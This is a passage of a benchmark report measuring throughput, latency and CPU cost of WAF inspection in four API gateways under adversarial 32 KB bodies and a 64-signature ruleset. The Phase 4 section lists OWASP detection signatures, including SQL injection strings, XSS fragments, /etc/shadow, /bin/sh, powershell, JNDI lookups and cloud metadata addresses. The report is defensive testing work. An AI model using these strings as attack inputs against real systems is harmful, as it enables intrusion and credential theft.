Workload: `POST /api/v1/events` (`wrk -t4 -c256`), `32,768 B` `text/plain` POST bodies rotating across `string.rep("#", 32768)`, `string.rep("/*", 16384)`, and `string.rep("-", 32768)` (`0` non-2xx responses, `0` socket errors across all four gateways). All `(±X.X%)` and `(±X.XX pp)` deltas are computed strictly against each gateway's own **Phase 1B (32 KB Raw POST, WAF Disabled)** baseline at identical concurrency (`-t4 -c256`) and byte framing.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P1B 32KB Raw)** | | | | |
| Throughput (`req/s`) | **11,314.0** (-48.1%) | **17,767.1** (-3.3%) | **9,802.7** (-42.8%) | **10,931.5** (-47.2%) |
| Latency P50 (`ms`) | 22.02 (+92.1%) | 14.06 (+3.5%) | 24.37 (+66.2%) | 23.39 (+94.6%) |
| Latency P90 (`ms`) | 29.05 (+94.4%) | 18.76 (+6.7%) | 34.90 (+89.2%) | 29.61 (+85.3%) |
| Latency P99 (`ms`) | 36.42 (+94.9%) | 24.75 (+6.1%) | 57.26 (+122.4%) | 35.59 (+75.8%) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 73.7 (+12.6%) | 241.9 (+2.8%) | 1,531.3 (+6.5%) | 44.0 (+7.3%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 48.6% / 16.4% / 15.5% | 23.1% / 27.7% / 18.5% | 47.9% / 16.4% / 15.7% | 45.3% / 16.1% / 14.9% |
| KVM Host CPU Steal (`%st`) | 11.84% | 14.58% | 11.70% | 10.54% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.02 | 0.00 / 2.00 | 0.00 / 2.01 | 0.02 / 0.01 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 802,748.6 (+167.6%) | 452,730.5 (+5.8%) | 962,025.2 (+103.1%) | 782,334.2 (+153.6%) |
| `instructions / req` | 1,307,216.9 (+829.8%) | 192,843.2 (+4.5%) | 1,020,440.1 (+380.7%) | 1,310,685.8 (+827.9%) |
| `user / kernel` insns/req | 1,051,345 / 134,128 | 70,003 / 122,877 | 771,248 / 156,054 | 1,059,179 / 130,930 |
| `IPC` (`insn / cycle`) | 1.628 | 0.426 | 1.061 | 1.675 |
| Kernel Cycles Share (`cycles:k %`) | 38.85% (-48.33 pp) | 64.20% (-0.78 pp) | 39.59% (-21.45 pp) | 39.33% (-36.77 pp) |
| Branch Miss Rate (`%`) | 0.12% (-1.33 pp) | 1.61% (-0.25 pp) | 0.86% (-1.18 pp) | 0.15% (-1.11 pp) |
| L1-dcache Load Miss Rate (`%`) | 3.36% (-13.57 pp) | 18.39% (+0.63 pp) | 8.02% (-9.23 pp) | 4.82% (-16.62 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.18 (-11.4%) | 6.65 (-1.4%) | 6.43 (-3.0%) | 4.87 (+3.3%) |
| `epoll_wait / req` | 0.08 | 0.14 | 0.05 | 0.22 |
| `read / recv* / req` | 2.60 | 2.78 | 2.71 | 1.93 |
| `write* / send* / req` | 1.74 | 1.84 | 1.80 | 1.87 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 80 | 37 | 157 | 0 |
| `irq:softirq_entry / req` | 4.15 | 2.34 | 4.48 | 4.32 |

**Sources of Measurement Variance / Error (Phase 3B):**
- **Full Anti-Evasion Stage B Execution vs Regex-Only / URI-Only Scanning**: Because `100%` of Phase 3B payloads consist exclusively of SQL comment delimiters (`#`, `/*`, `--`), Aurora `waf_lite` triggers its full Stage B SQL comment-stripping and normalization pass on every 32 KB body (`11,314.0 RPS`, `-48.1%` vs P1B, `1,307,216.9 insns/req` vs `140,584.1` in P1B, `P99 36.42 ms`, `RSS 73.7 MiB`, `mm = 80`), demonstrating bounded linear `O(N)` scaling in its 32 KiB TLS scratch buffer without quadratic timeout collapse or heap growth.
- **Peer Scanning Cost vs Detection Trade-off**: Against their respective `P1B` 32 KB raw baselines, APISIX `uri-blocker` changed by `-3.3%` (`17,767.1 RPS` vs `18,371.2 RPS`) because it skips POST bodies entirely; Kong `injection-protection` changed by `-42.8%` (`9,802.7 RPS` vs `17,127.9 RPS`, `1,020,440.1 insns/req`) running raw PCRE without SQL comment stripping; and HAProxy changed by `-47.2%` (`10,931.5 RPS` vs `20,712.5 RPS`, `1,310,685.8 insns/req`) running `option http-buffer-request` + `url_dec(1),lower` + regex without SQL comment stripping (both Kong and HAProxy leaked SQL-comment evasion vectors `V06`, `V07`, and `V08` in Section 4.2).
- **KVM Steal & Shared Load/Origin Host**: Guest CPU steal in Phase 3B ranged from `10.54%` to `14.58%`. Both `wrk` and the `:8081` origin share `4` vCPUs on `velda-obs`, though standalone origin verification (`114,444.7 RPS` at 32 KB POST) remained more than `5x` above all proxied throughputs.

---

## 6. Phase 4 — High-Cardinality Ruleset Scaling (`64` OWASP Signatures vs `4` Signatures)

Evaluates ruleset cardinality scaling (`16x` signature count) across all four gateways using the identical binaries, `velda-gw` `bench-clean` snapshot reverts, `tc netem` shaping, and 4-pass telemetry protocol as Phases 1–3. All four gateways enforce the same `64` unique lowercase OWASP signatures (a strict superset of the `4` Phase 2/3 signatures): `20` SQLi (`union select`, `union all select`, `' or '1'='1`, `" or "1"="1`, `or 1=1`, `and 1=1`, `sleep(`, `benchmark(`, `waitfor delay`, `pg_sleep(`, `information_schema`, `load_file(`, `into outfile`, `into dumpfile`, `group_concat(`, `extractvalue(`, `updatexml(`, `char(`, `exec xp_`, `drop table`), `14` XSS (`<script`, `</script>`, `javascript:`, `vbscript:`, `onerror=`, `onload=`, `onmouseover=`, `onfocus=`, `onclick=`, `document.cookie`, `document.domain`, `window.location`, `<iframe`, `<svg/onload`), `10` Path Traversal / LFI (`../`, `/etc/passwd`, `/etc/shadow`, `/proc/self/environ`, `/proc/version`, `win.ini`, `boot.ini`, `web.config`, `.htaccess`, `.env`), `10` RCE / Cmd Injection (`$(`, `` `whoami` ``, `;cat `, `|cat `, `&&cat `, `/bin/sh`, `/bin/bash`, `cmd.exe`, `powershell`, `() { :;`), and `10` JNDI / SSTI / XXE / SSRF (`${jndi:`, `${env:`, `${sys:`, `{{7*7}}`, `<%=`, `<!entity`, `<!doctype`, `169.254.169.254`, `metadata.google.internal`, `file:///`).

- **Native-Peak 64-Signature Configurations**:
  - **Aurora Edge (`waf_lite`)**: `patterns` list of all `64` signatures compiled into one case-insensitive `AhoCorasickKind::DFA` (`inspect_headers` allowlist of 4 headers, `max_body_bytes: 32768`).
  - **Apache APISIX `3.21.0` (`uri-blocker`)**: `block_rules` 64-element array of escaped PCRE regexes (`case_insensitive: true`, `rejected_code: 403`). A 4s A/B check on `velda-gw` measured `32,805.4 RPS` for the 64-element `block_rules` array vs `32,365.7 RPS` for a single combined alternation, so the native `array` configuration was selected.
  - **Kong `3.16.0.4` (`injection-protection`)**: single combined case-insensitive PCRE alternation `(?i)(?:...)` in `custom_injections` across `path_and_query`, `headers`, and `body` (`enforcement_mode: block`, `error_status_code: 403`).
  - **HAProxy `3.4.9` (Native ACLs)**: single combined PCRE2 JIT alternation `(?:...)` across all 7 native `acl waf_hit` fetches (`path,url_dec,lower`, `query,url_dec(1),lower`, 4 `hdr(...),url_dec,lower`, `req.body,url_dec(1),lower`; `http-request deny deny_status 403`).
- **Domain Probe & Active-Signature Sanity (`64` Signatures)**: Re-running the 15-vector domain probe produced identical cell-for-cell outcomes to Section 4.2 across all four gateways (`3/3` clean controls passed `200`, `0` false positives; Aurora `9` WAF-403 + `3` parser-400 = `12/12` prevented, `0` leaked; APISIX `1` + `3` = `4/12`, `8` leaked; Kong `4` + `3` = `7/12`, `5` leaked; HAProxy `5` + `2` = `7/12`, `5` leaked). Five additional URI sanity checks targeting new 64-pattern signatures (`drop table`, `<iframe`, `/etc/shadow` in query, `169.254.169.254`, `powershell`) returned `403` across all four gateways. (During sanity verification, Kong `injection-protection` split URI paths on `/` into individual segments, so slash-containing patterns such as `/etc/shadow` matched in query/header/body fields rather than raw path strings.)

### 6.1 Phase 4A — Mixed 95/5 (`64` Signatures, `-c512`)

Workload: identical to Phase 2 (`wrk -t4 -c512`, `wrk_p2_waf.lua`: `70%` clean GET + `25%` 2 KB clean JSON POST + `5%` obfuscated attacks), with `64` active OWASP signatures. Deltas show `(P2-4pat: ..., P1: ...)` against each gateway's own 4-signature Phase 2 run and Phase 1 raw baseline.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P2-4pat & P1 Raw)** | | | | |
| Throughput (`req/s`) | **48,316.4** (P2-4pat: +2.5%, P1: -7.9%) | **31,857.8** (P2-4pat: +3.4%, P1: -10.2%) | **17,250.1** (P2-4pat: -7.8%, P1: -44.1%) | **29,783.1** (P2-4pat: -22.0%, P1: -36.2%) |
| Latency P50 (`ms`) | 10.28 (P2-4pat: -2.3%, P1: +8.4%) | 15.78 (P2-4pat: -3.9%, P1: +10.6%) | 27.62 (P2-4pat: +10.7%, P1: +73.3%) | 17.04 (P2-4pat: +31.3%, P1: +60.8%) |
| Latency P90 (`ms`) | 13.81 (P2-4pat: -2.1%, P1: +10.7%) | 20.00 (P2-4pat: -1.1%, P1: +11.0%) | 39.90 (P2-4pat: +2.5%, P1: +88.1%) | 22.00 (P2-4pat: +22.8%, P1: +55.4%) |
| Latency P99 (`ms`) | 17.94 (P2-4pat: -1.0%, P1: +12.8%) | 25.08 (P2-4pat: +0.1%, P1: +9.4%) | 89.56 (P2-4pat: +1.0%, P1: +212.3%) | 27.57 (P2-4pat: +23.5%, P1: +51.5%) |
| Blocked `403` Share (`%` of `3 x 8s` reqs) | **5.00%** (58,185 / 1,163,976) | **1.00%** (7,658 / 766,057) | **3.00%** (12,515 / 417,065) | **3.00%** (21,596 / 720,006) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 71.5 (P2-4pat: +2.8%, P1: +10.0%) | 237.9 (P2-4pat: +0.9%, P1: +1.1%) | 1,224.2 (P2-4pat: -4.1%, P1: -15.4%) | 56.1 (P2-4pat: +0.0%, P1: +37.4%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 16.8% / 30.1% / 18.4% | 36.1% / 28.6% / 16.0% | 54.4% / 19.0% / 11.9% | 42.6% / 23.3% / 15.2% |
| KVM Host CPU Steal (`%st`) | 13.29% | 12.40% | 7.62% | 11.36% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 1.96 | 0.00 / 1.99 | 0.00 / 1.98 | 0.00 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 148,994.2 (P2-4pat: +5.2%, P1: +29.5%) | 305,543.2 (P2-4pat: +16.9%, P1: +27.3%) | 700,867.3 (P2-4pat: +26.4%, P1: +158.8%) | 315,165.3 (P2-4pat: +68.0%, P1: +103.1%) |
| `instructions / req` | 87,935.8 (P2-4pat: +1.7%, P1: +40.2%) | 149,693.2 (P2-4pat: +13.8%, P1: +21.1%) | 549,625.9 (P2-4pat: +73.9%, P1: +288.7%) | 324,446.8 (P2-4pat: +157.4%, P1: +265.3%) |
| `user / kernel` insns/req | 35,950 / 51,866 | 82,114 / 61,579 | 389,344 / 123,197 | 238,135 / 59,263 |
| `IPC` (`insn / cycle`) | 0.590 | 0.490 | 0.784 | 1.029 |
| Kernel Cycles Share (`cycles:k %`) | 73.36% (P2-4pat: -0.11 pp, P1: -6.52 pp) | 51.22% (P2-4pat: -2.54 pp, P1: -2.90 pp) | 38.50% (P2-4pat: -5.07 pp, P1: -12.15 pp) | 44.37% (P2-4pat: -16.59 pp, P1: -22.00 pp) |
| Branch Miss Rate (`%`) | 1.36% (P2-4pat: +0.01 pp, P1: -0.03 pp) | 1.70% (P2-4pat: +0.15 pp, P1: +0.08 pp) | 1.38% (P2-4pat: -0.69 pp, P1: -0.33 pp) | 0.65% (P2-4pat: -0.34 pp, P1: -0.39 pp) |
| L1-dcache Load Miss Rate (`%`) | 9.41% (P2-4pat: +0.40 pp, P1: -1.26 pp) | 13.85% (P2-4pat: -0.75 pp, P1: +0.01 pp) | 5.86% (P2-4pat: -4.65 pp, P1: -7.74 pp) | 2.77% (P2-4pat: -5.41 pp, P1: -6.09 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 5.22 (P2-4pat: +0.8%, P1: +4.7%) | 4.96 (P2-4pat: -3.8%, P1: +4.1%) | 5.20 (P2-4pat: -0.2%, P1: +8.4%) | 3.91 (P2-4pat: -0.6%, P1: -9.3%) |
| `epoll_wait / req` | 0.21 | 0.03 | 0.02 | 0.07 |
| `read / recv* / req` | 2.06 | 2.01 | 2.08 | 1.85 |
| `write* / send* / req` | 1.83 | 1.78 | 1.84 | 1.85 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 0 | 81 | 5,556 | 0 |
| `irq:softirq_entry / req` | 1.27 | 1.95 | 3.07 | 2.00 |

**Sources of Measurement Variance / Error (Phase 4A):**
- **Compiled DFA vs Backtracking Regex Alternation on Mixed Headers & 2 KB Bodies**: Scaling from `4` to `64` signatures (`16x`) shifted Aurora `waf_lite` by `+2.5%` in throughput (`48,316.4 RPS`, `-7.9%` vs P1) and `+1.7%` in instructions/req (`87,935.8` vs `86,468.3`), while blocking `5.00%` of requests. APISIX `uri-blocker` shifted by `+3.4%` (`31,857.8 RPS`, `+13.8%` insns/req to `149,693.2`) because it scans only the short `request_uri` and skips headers and POST bodies (`1.00%` blocked). Among regex-based full-request inspectors, Kong `injection-protection` dropped `-7.8%` (`17,250.1 RPS`, `+73.9%` insns/req to `549,625.9`) and HAProxy dropped `-22.0%` (`29,783.1 RPS`, `+157.4%` insns/req to `324,446.8`).
- **Cross-Run KVM Steal Variance**: Small positive RPS shifts on Aurora (`+2.5%`, steal `13.29%` vs `13.48%` in P2) and APISIX (`+3.4%`, steal `12.40%` vs `12.96%` in P2) fall within cross-session KVM scheduling variance; PMU `instructions / req` isolates per-request CPU work independent of host steal.

### 6.2 Phase 4B — Large Body `16 KB` Clean JSON (`64` Signatures, `-c256`)

Workload: identical to Phase 3A (`wrk -t4 -c256`, `wrk_p3a_16k.lua`: `16,370 B` clean JSON POST with uppercase keys and 4 headers, `0` non-2xx responses across all four gateways), with `64` active OWASP signatures. Deltas compare strictly against each gateway's own 4-signature **Phase 3A (`P3A-4pat`)** run at identical concurrency (`-t4 -c256`) and payload size.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P3A-4pat)** | | | | |
| Throughput (`req/s`) | **21,705.8** (+4.6%) | **20,121.0** (+5.4%) | **3,238.9** (-65.0%) | **4,002.7** (-73.3%) |
| Latency P50 (`ms`) | 11.45 (-4.6%) | 12.44 (-4.1%) | 79.33 (+197.3%) | 61.21 (+258.8%) |
| Latency P90 (`ms`) | 15.12 (-4.7%) | 16.30 (-6.4%) | 85.48 (+167.1%) | 76.42 (+241.8%) |
| Latency P99 (`ms`) | 19.64 (-6.5%) | 21.10 (-9.1%) | 98.66 (+110.6%) | 84.43 (+207.1%) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 72.0 (+2.7%) | 241.5 (+0.5%) | 1,452.4 (-0.7%) | 39.5 (+4.0%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 26.3% / 25.2% / 18.2% | 26.4% / 27.8% / 18.3% | 80.2% / 3.4% / 6.5% | 77.2% / 3.6% / 7.0% |
| KVM Host CPU Steal (`%st`) | 13.58% | 14.47% | 3.76% | 4.14% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.01 | 0.00 / 2.00 | 0.00 / 2.02 | 0.00 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 400,163.4 (+1.1%) | 410,189.7 (+2.1%) | 3,558,887.9 (+242.4%) | 2,775,349.5 (+397.2%) |
| `instructions / req` | 407,239.6 (+0.9%) | 187,888.1 (+2.7%) | 6,886,067.3 (+421.9%) | 5,719,606.2 (+654.4%) |
| `user / kernel` insns/req | 276,852 / 107,567 | 81,094 / 104,093 | 5,950,397 / 147,979 | 4,907,159 / 147,066 |
| `IPC` (`insn / cycle`) | 1.018 | 0.458 | 1.935 | 2.061 |
| Kernel Cycles Share (`cycles:k %`) | 59.63% (-0.14 pp) | 59.74% (-1.68 pp) | 11.00% (-21.66 pp) | 13.70% (-29.38 pp) |
| Branch Miss Rate (`%`) | 0.50% (+0.01 pp) | 1.83% (+0.15 pp) | 0.40% (-0.37 pp) | 0.31% (+0.05 pp) |
| L1-dcache Load Miss Rate (`%`) | 4.84% (+0.14 pp) | 16.08% (-0.34 pp) | 0.60% (-2.76 pp) | 0.42% (-4.35 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.85 (+3.4%) | 6.75 (+1.1%) | 6.50 (-2.2%) | 4.10 (-7.7%) |
| `epoll_wait / req` | 0.23 | 0.17 | 0.04 | 0.06 |
| `read / recv* / req` | 2.81 | 2.81 | 2.72 | 1.90 |
| `write* / send* / req` | 1.88 | 1.87 | 1.80 | 1.87 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 5,270 | 72 | 116 | 0 |
| `irq:softirq_entry / req` | 2.69 | 2.48 | 8.60 | 8.12 |

**Sources of Measurement Variance / Error (Phase 4B):**
- **O(N) DFA Invariance vs 64-Branch PCRE Alternation Across 16 KB Bodies**: With `64` signatures active on every `16 KB` JSON body, Aurora `waf_lite` recorded `21,705.8 RPS` (`+4.6%` vs P3A) and `407,239.6 insns/req` (`+0.9%` vs `403,455.1` in P3A, `P99 19.64 ms`, `RSS 72.0 MiB`), reflecting single-transition-per-byte DFA execution independent of pattern count. APISIX `uri-blocker` recorded `20,121.0 RPS` (`+5.4%` vs P3A, `187,888.1 insns/req`) because it does not read or scan POST bodies. In contrast, evaluating 64-branch regex alternation across 16 KB of ASCII JSON keys/values increased HAProxy's instructions/req by `+654.4%` (`5,719,606.2` vs `758,142.7`, throughput `4,002.7 RPS`, `-73.3%`, `P99 84.43 ms`) and increased Kong's instructions/req by `+421.9%` (`6,886,067.3` vs `1,319,436.1`, throughput `3,238.9 RPS`, `-65.0%`, `P99 98.66 ms`).
- **Host CPU Steal Shift Under User-Space Saturation**: Guest KVM steal dropped to `3.76%` (Kong) and `4.14%` (HAProxy) compared to `13.58%` (Aurora) and `14.47%` (APISIX), because CPU-bound regex evaluation reduced packet rates and concurrent host vCPU contention from `velda-obs`.

### 6.3 Phase 4C — Adversarial `32 KB` DoS (`64` Signatures, `-c256`)

Workload: identical to Phase 3B (`wrk -t4 -c256`, `wrk_p3b_32k_dos.lua`: `32,768 B` `text/plain` POST bodies rotating across `####...`, `/*/*...`, and `----...`, `0` non-2xx responses, `0` socket errors across all four gateways), with `64` active OWASP signatures. Deltas show `(P3B-4pat: ..., P1B: ...)` against each gateway's own 4-signature Phase 3B run and Phase 1B 32 KB raw baseline at identical `-t4 -c256` concurrency.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P3B-4pat & P1B 32KB Raw)** | | | | |
| Throughput (`req/s`) | **12,071.4** (P3B-4pat: +6.7%, P1B: -44.6%) | **17,846.1** (P3B-4pat: +0.4%, P1B: -2.9%) | **5,356.3** (P3B-4pat: -45.4%, P1B: -68.7%) | **5,883.7** (P3B-4pat: -46.2%, P1B: -71.6%) |
| Latency P50 (`ms`) | 20.94 (P3B-4pat: -4.9%, P1B: +82.7%) | 13.94 (P3B-4pat: -0.9%, P1B: +2.7%) | 46.61 (P3B-4pat: +91.3%, P1B: +217.9%) | 43.79 (P3B-4pat: +87.2%, P1B: +264.3%) |
| Latency P90 (`ms`) | 26.54 (P3B-4pat: -8.6%, P1B: +77.6%) | 18.36 (P3B-4pat: -2.1%, P1B: +4.4%) | 61.10 (P3B-4pat: +75.1%, P1B: +231.2%) | 52.88 (P3B-4pat: +78.6%, P1B: +230.9%) |
| Latency P99 (`ms`) | 31.69 (P3B-4pat: -13.0%, P1B: +69.6%) | 23.68 (P3B-4pat: -4.3%, P1B: +1.5%) | 79.67 (P3B-4pat: +39.1%, P1B: +209.4%) | 58.86 (P3B-4pat: +65.4%, P1B: +190.7%) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 75.8 (P3B-4pat: +2.8%, P1B: +15.7%) | 243.7 (P3B-4pat: +0.7%, P1B: +3.6%) | 1,539.9 (P3B-4pat: +0.6%, P1B: +7.1%) | 44.9 (P3B-4pat: +2.1%, P1B: +9.6%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 48.4% / 17.3% / 15.7% | 24.7% / 27.9% / 18.3% | 70.2% / 6.6% / 9.7% | 67.2% / 7.4% / 9.8% |
| KVM Host CPU Steal (`%st`) | 12.07% | 14.55% | 6.70% | 6.55% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.02 | 0.00 / 2.00 | 0.00 / 2.01 | 0.02 / 0.01 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 868,945.4 (P3B-4pat: +8.2%, P1B: +189.6%) | 480,201.4 (P3B-4pat: +6.1%, P1B: +12.2%) | 2,105,581.8 (P3B-4pat: +118.9%, P1B: +344.4%) | 1,723,176.0 (P3B-4pat: +120.3%, P1B: +458.5%) |
| `instructions / req` | 1,399,582.2 (P3B-4pat: +7.1%, P1B: +895.5%) | 204,225.9 (P3B-4pat: +5.9%, P1B: +10.6%) | 3,629,226.2 (P3B-4pat: +255.7%, P1B: +1609.5%) | 3,571,845.9 (P3B-4pat: +172.5%, P1B: +2428.7%) |
| `user / kernel` insns/req | 1,127,560 / 145,369 | 76,754 / 126,583 | 3,084,118 / 157,619 | 3,042,208 / 148,174 |
| `IPC` (`insn / cycle`) | 1.611 | 0.425 | 1.724 | 2.073 |
| Kernel Cycles Share (`cycles:k %`) | 39.57% (P3B-4pat: +0.72 pp, P1B: -47.61 pp) | 62.35% (P3B-4pat: -1.84 pp, P1B: -2.63 pp) | 21.36% (P3B-4pat: -18.24 pp, P1B: -39.68 pp) | 22.71% (P3B-4pat: -16.62 pp, P1B: -53.39 pp) |
| Branch Miss Rate (`%`) | 0.13% (P3B-4pat: +0.00 pp, P1B: -1.33 pp) | 1.73% (P3B-4pat: +0.12 pp, P1B: -0.12 pp) | 0.24% (P3B-4pat: -0.62 pp, P1B: -1.79 pp) | 0.07% (P3B-4pat: -0.08 pp, P1B: -1.19 pp) |
| L1-dcache Load Miss Rate (`%`) | 3.39% (P3B-4pat: +0.03 pp, P1B: -13.53 pp) | 17.91% (P3B-4pat: -0.48 pp, P1B: +0.15 pp) | 1.53% (P3B-4pat: -6.49 pp, P1B: -15.72 pp) | 1.10% (P3B-4pat: -3.72 pp, P1B: -20.34 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.65 (P3B-4pat: +7.7%, P1B: -4.6%) | 6.76 (P3B-4pat: +1.7%, P1B: +0.3%) | 6.67 (P3B-4pat: +3.8%, P1B: +0.7%) | 4.59 (P3B-4pat: -5.6%, P1B: -2.5%) |
| `epoll_wait / req` | 0.08 | 0.15 | 0.04 | 0.15 |
| `read / recv* / req` | 2.80 | 2.82 | 2.82 | 1.91 |
| `write* / send* / req` | 1.88 | 1.87 | 1.87 | 1.87 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 201 | 103 | 67 | 0 |
| `irq:softirq_entry / req` | 4.62 | 2.59 | 7.23 | 6.77 |

**Sources of Measurement Variance / Error (Phase 4C):**
- **Bounded Stage B Compaction + 64-Pattern DFA vs 64-Branch Regex Scanning**: On 32 KB SQL-comment DoS payloads, Aurora `waf_lite` sustained `12,071.4 RPS` (`+6.7%` vs P3B, `-44.6%` vs P1B; `1,399,582.2 insns/req`, `+7.1%` vs P3B, `P99 31.69 ms`, `RSS 75.8 MiB`, `mm = 201`), executing full Stage B comment-stripping plus 64-pattern DFA inspection with zero heap growth. APISIX `uri-blocker` remained flat at `17,846.1 RPS` (`+0.4%` vs P3B, `-2.9%` vs P1B) because it skips request bodies. HAProxy dropped to `5,883.7 RPS` (`-46.2%` vs P3B, `-71.6%` vs P1B; `3,571,845.9 insns/req`) and Kong dropped to `5,356.3 RPS` (`-45.4%` vs P3B, `-68.7%` vs P1B; `3,629,226.2 insns/req`).
- **Payload Alphabet Effect on Regex Alternation (Phase 4C vs Phase 4B) & KVM Steal**: Both Kong (`5,356.3 RPS` vs `3,238.9 RPS` in P4B) and HAProxy (`5,883.7 RPS` vs `4,002.7 RPS` in P4B) executed faster on `32 KB` repetitive delimiter bodies (`#`, `/*`, `-`) than on `16 KB` JSON bodies, because repetitive delimiter bytes trigger fewer candidate branch starts in the 64-pattern PCRE/PCRE2 alternation than mixed ASCII JSON text. Guest KVM steal ranged from `6.55%` to `14.55%`.
